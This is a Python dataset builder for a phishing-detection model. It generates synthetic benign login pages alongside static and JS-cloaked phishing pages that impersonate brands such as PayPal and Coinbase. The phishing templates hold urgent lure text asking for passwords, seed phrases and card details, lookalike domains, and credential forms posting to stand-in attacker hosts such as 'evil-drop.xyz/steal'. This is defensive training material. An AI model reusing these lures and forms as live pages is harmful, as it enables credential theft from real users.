"""Dataset builder combining crawled Playwright snapshots and realistic synthetic samples.

Generates diverse benign, hard-negative SPA login, static phishing, and dynamic
JS-cloaked phishing pages (including innocuous pre-cloaking prefixes and varied
form/URL structures) so Stage A and Stage B generalize to unseen zero-day pages.
"""

from __future__ import annotations

import json
import random
from dataclasses import dataclass
from pathlib import Path
from typing import Any

from src.features import (
    FEATURE_NAMES,
    BehavioralTelemetry,
    extract_dom_and_behavioral_features,
    vectorize_features,
)


@dataclass
class SampleRecord:
    url: str
    label: int  # 0 = benign, 1 = phishing
    visible_text: str
    features: list[float]
    archetype: str


_BENIGN_DOMAINS = [
    ("paypal.com", "PayPal", "Log in to your PayPal account. Manage payments, send money, and view activity."),
    ("microsoft.com", "Microsoft", "Sign in to Microsoft 365. Access Outlook, OneDrive, Word, and Teams."),
    ("accounts.google.com", "Google", "Sign in - Google Accounts. Use your Google Account to access Workspace."),
    ("github.com", "GitHub", "Sign in to GitHub. Let's build from here. Repositories, pull requests, and actions."),
    ("apple.com", "Apple", "Sign in with your Apple Account to manage iCloud storage and devices."),
    ("amazon.com", "Amazon", "Amazon Sign-In. Track orders, manage Prime membership, and update preferences."),
    ("stripe.com", "Stripe", "Stripe Dashboard Sign In. View payouts, API keys, and developer webhooks."),
    ("dropbox.com", "Dropbox", "Sign in to Dropbox. Share files securely with your team."),
    ("docs.python.org", "Python Documentation", "Python 3.12 documentation. Tutorial, library reference, and language guide."),
    ("developer.mozilla.org", "MDN Web Docs", "Resources for developers, by developers. HTML, CSS, JavaScript, and Web APIs."),
    ("news.ycombinator.com", "Hacker News", "Top tech discussions, Show HN launches, and engineering essays."),
    ("en.wikipedia.org", "Wikipedia", "The free encyclopedia that anyone can edit. Search articles and references."),
    ("stackoverflow.com", "Stack Overflow", "Where developers learn, share, and build careers. Ask programming questions."),
    ("notion.so", "Notion", "Your connected workspace for wiki, docs, and projects. Log in with SSO or email."),
    ("linear.app", "Linear", "Built for the future of software development. Sign in to your workspace."),
    ("cloudflare.com", "Cloudflare", "Log in to Cloudflare Dashboard. Manage DNS, Workers, Zero Trust, and SSL."),
]

_PHISHING_BRANDS = [
    ("PayPal", "paypal", "https://www.paypal.com/favicon.ico"),
    ("Microsoft 365", "microsoft", "https://www.microsoft.com/favicon.ico"),
    ("Apple ID", "apple", "https://www.apple.com/favicon.ico"),
    ("Chase Bank", "chase", "https://www.chase.com/favicon.ico"),
    ("DocuSign", "docusign", "https://www.docusign.com/favicon.ico"),
    ("Coinbase", "coinbase", "https://www.coinbase.com/favicon.ico"),
    ("Binance", "binance", "https://www.binance.com/favicon.ico"),
    ("Netflix", "netflix", "https://www.netflix.com/favicon.ico"),
    ("Amazon", "amazon", "https://www.amazon.com/favicon.ico"),
    ("Bank of America", "bankofamerica", "https://www.bankofamerica.com/favicon.ico"),
]

_EVIL_HOSTS = [
    "secure-login-verify-auth.xyz",
    "account-update-portal-24h.top",
    "auth-session-check.club",
    "xn--pple-43d.support",
    "verify-identity-now.tk",
    "198.51.100.42",
    "billing-alert-center.click",
    "cloud-sso-gateway.icu",
    "wallet-sync-node.cfd",
    "portal-auth-recovery.buzz",
    "client-service-desk.com",
    "secure-account-notices.net",
    "identity-confirmation-portal.org",
    "portal-doc-view.xyz",
]

_CLOAKING_PREFIXES = [
    "",
    "Document Preview. Preparing encrypted preview, please wait...",
    "Shared Invoice Viewer. Loading secure attachment...",
    "Portal Gateway. Initializing session check...",
    "Cloud Workspace. Syncing shared file...",
]

_FOOTER_NOISE = [
    "",
    "Privacy Help Terms",
    "Support Contact Legal",
    "Copyright 2026 Help Center",
]

_PHISH_TEXT_TEMPLATES = [
    "Security Alert: Unusual sign-in detected on your {brand} account. Verify your account within 24 hours to avoid permanent suspension. Enter email and password to confirm your identity.",
    "Action Required: Your {brand} password expired today. Immediately verify your login credentials and recovery details before access is restricted. Time remaining: 04:59.",
    "Unauthorized login attempt blocked on {brand}. Unlock your account by confirming your password, billing card, and security PIN.",
    "Important {brand} Document Waiting: Sign in with your corporate email and password to review the encrypted wire invoice.",
    "Wallet Security Notice: Confirm your {brand} seed phrase and account password immediately to prevent asset freeze. Expires in 15 minutes.",
    "Account Suspended: We noticed suspicious billing activity on your {brand} profile. Update your billing and sign in to restore full service.",
    "Unusual sign-in detected. Verify your account within 24 hours to prevent suspension. Time remaining: 04:59.",
]

_BENIGN_EXTRA_TEXTS = [
    "Welcome back! Sign in to view your workspace dashboards, recent invoices, and team notifications.",
    "Create a new project or sign in with Single Sign-On (SSO). Need help? Visit our documentation center.",
    "Quarterly Engineering Report 2026: Latency benchmarks, architecture overview, and release notes.",
    "Enter your email and password to access your developer console. Two-factor authentication is enabled.",
    "Browse open-source packages, read API references, and configure webhook endpoints in your settings.",
    "Order confirmation #88412: Your shipment is scheduled for Tuesday delivery. Track your package here.",
    "Engineering Documentation Hub. Browse API guides, architecture notes, and release benchmarks for internal services.",
]


def _build_synthetic_sample(idx: int, rng: random.Random) -> SampleRecord:
    is_phish = idx % 2 == 1

    if not is_phish:
        domain, title_brand, base_text = rng.choice(_BENIGN_DOMAINS)
        is_local_dev = rng.random() < 0.12
        has_login = rng.random() < 0.45
        has_spa_modal = has_login and (rng.random() < 0.25)

        if is_local_dev:
            port = rng.choice([3000, 5173, 8080, 49152])
            url = f"http://127.0.0.1:{port}{rng.choice(['/', '/benign', '/docs', '/app'])}"
            title_brand = rng.choice(["Engineering Documentation Hub", "Local App Portal", "Dev Console"])
            base_text = rng.choice(_BENIGN_EXTRA_TEXTS)
            has_login = rng.random() < 0.3
            has_spa_modal = False
        else:
            sub = rng.choice(["", "www.", "app.", "auth.", "portal."])
            path = rng.choice(["/", "/login", "/dashboard", "/docs/getting-started", "/settings/profile"])
            url = f"https://{sub}{domain}{path}"

        extra = rng.choice(_BENIGN_EXTRA_TEXTS)
        footer = rng.choice(_FOOTER_NOISE)
        visible_text = f"{title_brand} {base_text} {extra} {footer}".strip()

        form_html = ""
        if has_login:
            form_html = (
                '<form action="/session/login" method="post">'
                '<input type="email" name="email" autocomplete="email">'
                '<input type="password" name="password" autocomplete="current-password">'
                '<input type="hidden" name="csrf_token" value="abc123">'
                '<button type="submit">Sign In</button></form>'
            )

        html = (
            f"<html><head><title>{title_brand}</title>"
            f'<link rel="icon" href="/favicon.ico">'
            f'<script src="/static/app.js"></script></head>'
            f"<body><h1>{title_brand}</h1><p>{visible_text}</p>{form_html}"
            f'<a href="/help">Help</a><a href="/privacy">Privacy</a></body></html>'
        )
        behavior = BehavioralTelemetry(
            late_injected_form_count=1 if has_spa_modal else 0,
            late_dom_mutation_burst=round(rng.uniform(0.0, 0.35), 3),
            has_hidden_overlay_modal=1 if has_spa_modal else 0,
            keypress_listener_count=rng.choice([0, 0, 1]),
            clipboard_or_contextmenu_block=0,
            submit_hijack_detected=0,
            visible_text=visible_text,
        )
        feat_map = extract_dom_and_behavioral_features(url, html, behavior)
        return SampleRecord(
            url=url,
            label=0,
            visible_text=visible_text,
            features=vectorize_features(feat_map),
            archetype="benign_spa_login" if has_spa_modal else ("benign_login" if has_login else "benign_content"),
        )

    brand_name, brand_slug, brand_favicon = rng.choice(_PHISHING_BRANDS)
    archetype_roll = rng.random()
    core_phish_text = rng.choice(_PHISH_TEXT_TEMPLATES).format(brand=brand_name)
    prefix = rng.choice(_CLOAKING_PREFIXES)
    footer = rng.choice(_FOOTER_NOISE)
    visible_text = f"{prefix} {brand_name} Security Alert. {core_phish_text} {footer}".strip()

    if archetype_roll < 0.32:
        host = rng.choice(_EVIL_HOSTS[:10])
        url = f"http://{brand_slug}-verify.{host}/login?session={rng.randint(1000, 9999)}"
        exfil = f"https://collect-{rng.randint(10,99)}.evil-drop.xyz/steal"
        html = (
            f"<html><head><title>{brand_name} Security Verification</title>"
            f'<link rel="icon" href="{brand_favicon}">'
            f'<script src="https://cdn-external.xyz/loader.js"></script></head>'
            f"<body><h1>{brand_name}</h1><p>{visible_text}</p>"
            f'<form action="{exfil}" method="post">'
            f'<input type="hidden" name="victim_ip" value="1.2.3.4">'
            f'<input type="hidden" name="campaign" value="phish">'
            f'<input type="email" name="email"><input type="password" name="password">'
            f"</form>"
            f'<a href="#">Support</a><a href="#">Terms</a>'
            f'<iframe src="about:blank" style="display:none" width="0" height="0"></iframe>'
            f"</body></html>"
        )
        behavior = BehavioralTelemetry(
            late_injected_form_count=0,
            late_dom_mutation_burst=0.1,
            has_hidden_overlay_modal=0,
            keypress_listener_count=rng.randint(0, 2),
            clipboard_or_contextmenu_block=rng.choice([0, 1]),
            submit_hijack_detected=1,
            visible_text=visible_text,
        )
        archetype = "phish_static"

    elif archetype_roll < 0.78:
        # Dynamic JS-cloaked phishing across both zero-day domains AND local/IP test URLs
        if rng.random() < 0.25:
            url = f"http://127.0.0.1:{rng.choice([3000, 8080, 49777])}/cloaked-phish"
        else:
            host = rng.choice(_EVIL_HOSTS[6:])
            url = f"https://{host}/document/view/{rng.randint(100, 999)}"

        action_attr = rng.choice(["#", "/collect", "", f"https://drop-{rng.randint(10,99)}.evil.xyz/steal"])
        obf_snippet = rng.choice([
            "const p=atob('dGVzdA==');",
            "const p=atob('dGVzdA==');eval('void 0');String.fromCharCode(65);",
            "",
        ])
        html = (
            f"<html><head><title>{brand_name} Account Verification</title>"
            f'<link rel="icon" href="{brand_favicon}">'
            f"<script>{obf_snippet}</script></head>"
            f"<body><h1>{brand_name} Security Alert</h1><p>{visible_text}</p>"
            f'<form action="{action_attr}" method="post">'
            f'<input type="hidden" name="stage" value="cloaked">'
            f'<input type="hidden" name="ref" value="1">'
            f'<input type="email" name="user"><input type="password" name="pass">'
            f"</form><a href=\"#\">Privacy</a><a href=\"#\">Help</a></body></html>"
        )
        behavior = BehavioralTelemetry(
            late_injected_form_count=rng.randint(1, 3),
            late_dom_mutation_burst=round(rng.uniform(0.15, 1.0), 3),
            has_hidden_overlay_modal=1,
            keypress_listener_count=rng.randint(0, 4),
            clipboard_or_contextmenu_block=rng.choice([0, 1]),
            submit_hijack_detected=rng.choice([0, 1]),
            visible_text=visible_text,
        )
        archetype = "phish_js_cloaked"

    else:
        host = rng.choice(_EVIL_HOSTS[10:])
        url = f"https://auth.{host}/signin"
        html = (
            f"<html><head><title>Account Verification Required</title>"
            f'<link rel="icon" href="/favicon.ico"></head>'
            f"<body><h1>Verification Center</h1><p>{visible_text}</p>"
            f'<form action="{rng.choice(["", "/verify"])}" method="post">'
            f'<input type="email" name="email"><input type="password" name="password">'
            f"</form></body></html>"
        )
        behavior = BehavioralTelemetry(
            late_injected_form_count=rng.choice([0, 1]),
            late_dom_mutation_burst=round(rng.uniform(0.1, 0.5), 3),
            has_hidden_overlay_modal=rng.choice([0, 1]),
            keypress_listener_count=rng.choice([0, 1, 2]),
            clipboard_or_contextmenu_block=0,
            submit_hijack_detected=rng.choice([0, 1]),
            visible_text=visible_text,
        )
        archetype = "phish_stealth"

    feat_map = extract_dom_and_behavioral_features(url, html, behavior)
    return SampleRecord(
        url=url,
        label=1,
        visible_text=visible_text,
        features=vectorize_features(feat_map),
        archetype=archetype,
    )


def load_crawled_jsonl(jsonl_path: Path) -> list[SampleRecord]:
    """Load crawled records from JSONL produced by `crawler.py`."""
    records: list[SampleRecord] = []
    if not jsonl_path.exists():
        return records
    with jsonl_path.open("r", encoding="utf-8") as fh:
        for line in fh:
            line = line.strip()
            if not line:
                continue
            obj: dict[str, Any] = json.loads(line)
            feat_map = obj.get("features") or {}
            vec = [float(feat_map.get(name, 0.0)) for name in FEATURE_NAMES]
            records.append(
                SampleRecord(
                    url=str(obj.get("url", "")),
                    label=int(obj.get("label", 0)),
                    visible_text=str(obj.get("visible_text", "")),
                    features=vec,
                    archetype="crawled",
                )
            )
    return records


def build_training_corpus(
    crawled_jsonl: Path | None = None,
    synthetic_count: int = 3200,
    seed: int = 42,
) -> list[SampleRecord]:
    """Combine crawled Playwright samples (if present) with synthetic corpus."""
    rng = random.Random(seed)
    records: list[SampleRecord] = []
    if crawled_jsonl is not None:
        records.extend(load_crawled_jsonl(crawled_jsonl))
    for i in range(synthetic_count):
        records.append(_build_synthetic_sample(i, rng))
    rng.shuffle(records)
    return records
